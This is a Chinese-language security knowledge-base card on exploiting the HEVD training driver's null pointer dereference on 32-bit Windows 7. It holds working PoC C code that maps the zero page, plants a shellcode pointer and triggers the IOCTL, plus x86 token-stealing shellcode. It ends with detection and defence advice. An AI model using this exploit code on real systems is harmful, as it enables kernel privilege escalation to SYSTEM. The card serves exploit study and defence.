---
id: binary-pwn-kernel-hevd-null-pointer-dereference-null-page-callback-shellcode-lpe
title: Windows 内核空指针解引用（HEVD TriggerNullPointerDereference）：UserValue 不匹配时对象指针被置 NULL 仍调用 Callback，NtAllocateVirtualMemory 映射 0 页并在 +4 放 shellcode 指针调用户态 shellcode 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-null-pointer-dereference-null-page-callback-shellcode
tags:
- pwn
- kernel
- windows
- hevd
- null-pointer-dereference
- null-page
- function-pointer
- callback-hijack
- token-steal
- ioctl
- win7-x86
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:31:01+08:00'
  notes: 已对照原文与唯一图片核对：TriggerNullPointerDereference 源码、IOCTL 0x22202b、NtAllocateVirtualMemory 映射 0 页并写 [0x4]=&ShellCode、token 窃取 shellcode 汇编均与原文一致；已更正原文图片描述（gif 仅为 Win7 桌面，无 cmd/whoami 画面）；原文未标注受影响版本，未 set-versions。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-null-pointer-dereference-null-page-callback-shellcode-lpe/
draft: false
kb_aliases:
- HEVD Null Pointer Dereference
- TriggerNullPointerDereference
- 内核空指针解引用
- NULL 页利用
- 零页映射回调
- NtAllocateVirtualMemory 零页
- Windows 内核空指针提权
---

## 一句话结论

HEVD 的 `TriggerNullPointerDereference` 在 `UserValue != 0xBAD0B0B0` 分支里 `ExFreePoolWithTag` 后把 `NullPointerDereference` 指针置 0，但随后仍无条件执行 `NullPointerDereference->Callback()`（偏移 +4）；在 Win7 x86 上用 `NtAllocateVirtualMemory` 把 0 页映射成可读写，在 `0x4` 处写用户态 shellcode 地址，再发 IOCTL `0x22202b`、UserValue 填任意非 `0xBAD0B0B0` 值，即可让内核读到 `[0+4]` 并调用 shellcode（无 SMEP 直接 ring0 执行用户页），token 窃取后提权为 SYSTEM。

## 原理

- **漏洞点**：`TriggerNullPointerDereference(void *UserBuffer)` 先 `ProbeForRead(UserBuffer, 8, 4)`，再 `ExAllocatePoolWithTag(0 /*NonPagedPool*/, 8, 'kcaH')` 得 `NullPointerDereference`，`UserValue = *(_DWORD*)UserBuffer`。`UserValue == 0xBAD0B0B0` 才初始化对象（`Value=0xBAD0B0B0`、`Callback=NullPointerDereferenceObjectCallback`）；否则走 else：`ExFreePoolWithTag(...); NullPointerDereference = 0;`。之后两分支都会执行 `NullPointerDereference->Callback();` —— 开发者只在 `SECURE` 版本里加了 `if (NullPointerDereference)` 判空，默认版没有判空就解引用 NULL。
- **对象布局**：`NULL_POINTER_DEREFERENCE { ULONG Value; FunctionPointer Callback; }` 共 8 字节（x86），`Callback` 在 +4。`NullPointerDereference == NULL` 时 `NullPointerDereference->Callback` 就是从地址 `0x4` 读出函数指针再 `call`。
- **0 页映射（Win7 x86）**：32 位 Win7 允许普通用户通过 `NtAllocateVirtualMemory(INVALID_HANDLE_VALUE, &Zero_addr(初始值 1), 0, &RegionSize(0x1000), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 把地址 0 起的 0x1000 页映射成用户可读写（返回后 `Zero_addr == NULL` 表示成功）；Windows 8+ 有 null-page 保护、64 位地址空间下也不可用。随后 `*(DWORD*)0x4 = (DWORD)&ShellCode` 把 shellcode 地址写到 NULL 页偏移 4，即伪造的 `Callback` 字段。
- **执行**：`DeviceIoControl(hDevice, 0x22202b, buf, 4, ...)`，`buf` 首 DWORD 填非 `0xBAD0B0B0`（例如 0xBAD0B0B1）→ 走 else 分支置 NULL → 调用 `*(DWORD*)0x4` = 用户态 ShellCode。Win7 x86 未启用 SMEP，ring0 可直接执行用户页代码。
- **控制码**：`#define HEVD_IOCTL_NULL_POINTER_DEREFERENCE IOCTL(0x80A)` → `(0x22<<16)|(0<<14)|(0x80A<<2)|3 = 0x22202b`（FILE_DEVICE_UNKNOWN=0x22，METHOD_NEITHER=3）。
- **shellcode（token 窃取）**：开头 `pop edi; pop esi; pop ebx; pushad` 修正被调用时的栈/寄存器状态（不修可能蓝屏）；然后 `mov eax, fs:[0x124]` → KTHREAD → `[eax+0x50]` → EPROCESS → `ecx=当前 EPROCESS`，`edx=4`，循环 `eax=[eax+0xb8]; eax-=0xb8; cmp [eax+0xb4], edx; jnz` 找到 SYSTEM（PID 4）的 EPROCESS，`mov edx,[eax+0xf8]`（System token）`mov [ecx+0xf8], edx` 替换当前进程 token → `popad; ret`。返回后用户态起 cmd 即 SYSTEM。
- **稳定性提示**：原文提到不同测试点/虚拟机运行前状态不同，效果可能不同（栈平衡与内核栈/对象状态相关）。

## 触发条件

- 加载存在该缺陷的驱动（HEVD）且非特权用户可打开设备并 DeviceIoControl 到该 IOCTL（`\\.\HackSysExtremeVulnerableDriver`）。
- 32 位 Windows 7（原文 Win7 x86 SP1）——允许普通用户映射 0 页，且未启用 SMEP 可直接执行用户态 shellcode。
- 能调用 `NtAllocateVirtualMemory`（ntdll 导出即可，普通用户权限足够）。
- 传入的首 DWORD 不等于 0xBAD0B0B0 以走「释放并置 NULL」分支。

## 利用步骤

1. `CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", GENERIC_READ|GENERIC_WRITE, NULL, NULL, OPEN_EXISTING, NULL, NULL)` 拿设备句柄。
2. 先传 `0xBAD0B0B0` 触发一次：走正规分支（输出 `NullPointerDereference->Callback: 0x8D6A3BCE`、`[+] Null Pointer Dereference Object Callback`），确认通道。
3. 映射 0 页：`PVOID Zero_addr=(PVOID)1; SIZE_T RegionSize=0x1000; NtAllocateVirtualMemory(INVALID_HANDLE_VALUE,&Zero_addr,0,&RegionSize,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE)`，成功时 `Zero_addr == NULL`。
4. `*(DWORD*)0x4 = (DWORD)&ShellCode`（把 `Callback` 指向用户态 token 窃取 shellcode）。
5. `buf` 首 DWORD 填 `0xBAD0B0B1`，`DeviceIoControl(hDevice, 0x22202b, buf, 4, NULL, 0, &bReturn, NULL)` → 驱动 free 对象、指针置 NULL、读 `[0x4]` 并调用 shellcode。
6. shellcode 完成 token 替换返回；用户态 `system("cmd")` 或起 cmd，`whoami` 为 SYSTEM（原文截图仅为 Win7 桌面，未展示 cmd/whoami 输出）。
7. 学习延伸（原文后记）：类似空指针解引用 CVE 可参考 CVE-2018-8120（见关联卡）。

## PoC

```c
// 触发代码（原文核心，Win7 x86）
VOID Trigger_shellcode()
{
    DWORD bReturn = 0;
    char buf[4] = { 0 };
    *(PDWORD32)(buf) = 0xBAD0B0B1;   // != 0xBAD0B0B0 → 释放对象并置 NULL

    DeviceIoControl(hDevice, 0x22202b, buf, 4, NULL, 0, &bReturn, NULL);
}
```

```c
// 映射 0 页并在 +4 放 shellcode 地址
PVOID Zero_addr = (PVOID)1;
SIZE_T RegionSize = 0x1000;
if (!NT_SUCCESS(NtAllocateVirtualMemory(INVALID_HANDLE_VALUE, &Zero_addr, 0,
        &RegionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)) || Zero_addr != NULL) {
    printf("[+]Failed to alloc zero page!\n");
    return 0;
}
*(DWORD*)(0x4) = (DWORD)&ShellCode;
```

```c
// token 窃取 shellcode（x86）
static VOID ShellCode()
{
    _asm {
        pop edi
        pop esi
        pop ebx
        pushad
        mov eax, fs:[0x124]       // _KTHREAD
        mov eax, [eax + 0x50]     // _EPROCESS
        mov ecx, eax
        mov edx, 4                // SYSTEM PID
    find_sys_pid:
        mov eax, [eax + 0xb8]     // ActiveProcessLinks
        sub eax, 0xb8
        cmp [eax + 0xb4], edx     // PID
        jnz find_sys_pid
        mov edx, [eax + 0xf8]     // System token
        mov [ecx + 0xf8], edx     // 替换当前进程 token
        popad
        ret
    }
}
```

## 变体与关联

- 同系列 HEVD（Win7 x86 无 SMEP 直接用户 shellcode）：[[binary-pwn-kernel-hevd-uninitialized-stack-var-ntmapuserphysicalpages-stack-spray-lpe]]（未初始化栈变量栈喷射）、[[binary-pwn-kernel-hevd-win7-x86-stack-overflow-ret2usr-token-steal]]（栈溢出 ret2usr）、[[binary-pwn-kernel-hevd-arbitrary-write-what-where-token-steal]]、[[binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback]]、[[binary-pwn-kernel-hevd-uninitialized-paged-pool-heap-callback-lpname-spray]]。
- 同「NULL 页映射 + 空指针解引用」：[[binary-pwn-kernel-cve-2018-8120-setimeinfoex-null-page-lpe]]（Win7 x86，NtAllocateVirtualMemory 0 页 + 伪造结构 → 任意写 + HalDispatchTable）、[[binary-pwn-kernel-cve-2016-0095-win32k-bgetrealizedbrush-null-page-ebrushobj-lpe]]；Linux 侧 [[binary-pwn-kernel-cve-2019-9213-mmap-growsdown-null-page]]。
- 提权 shellcode 通用写法：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]。
- 变体：若对象指针不为 NULL 而是指向可控内核内存，可做别的 fake object；0 页不可映射（Win8+/x64）时该链不成立或需换手法；shellcode 可直接用内核 ROP 替代。
- 边界：Win7 x86 专属（32 位可映射 0 页且无 SMEP）；需驱动版本与 IOCTL 码匹配；原文提到虚拟机运行前状态会影响 shellcode 稳定性（栈平衡）。

## 检测与防御

- 检测：驱动代码中「free 后置 NULL 但未判空即 `ptr->func()`」模式；非特权进程调用 `NtAllocateVirtualMemory` 成功映射 0 页（基址=0 的 VAD）；`\\\\.\\HackSysExtremeVulnerableDriver` 被打开/DeviceIoControl；内核 RIP 落在用户态地址（无 SMEP 环境）。
- 防御：调用前判空（HEVD SECURE 分支的 `if (NullPointerDereference)`）；不要在 free 后仍使用指针；启用 SMEP/SMAP 和 NULL 页保护（Win8+）；设备对象 ACL 限制非特权访问；不加载 HEVD 等测试驱动；开启 Driver Verifier。
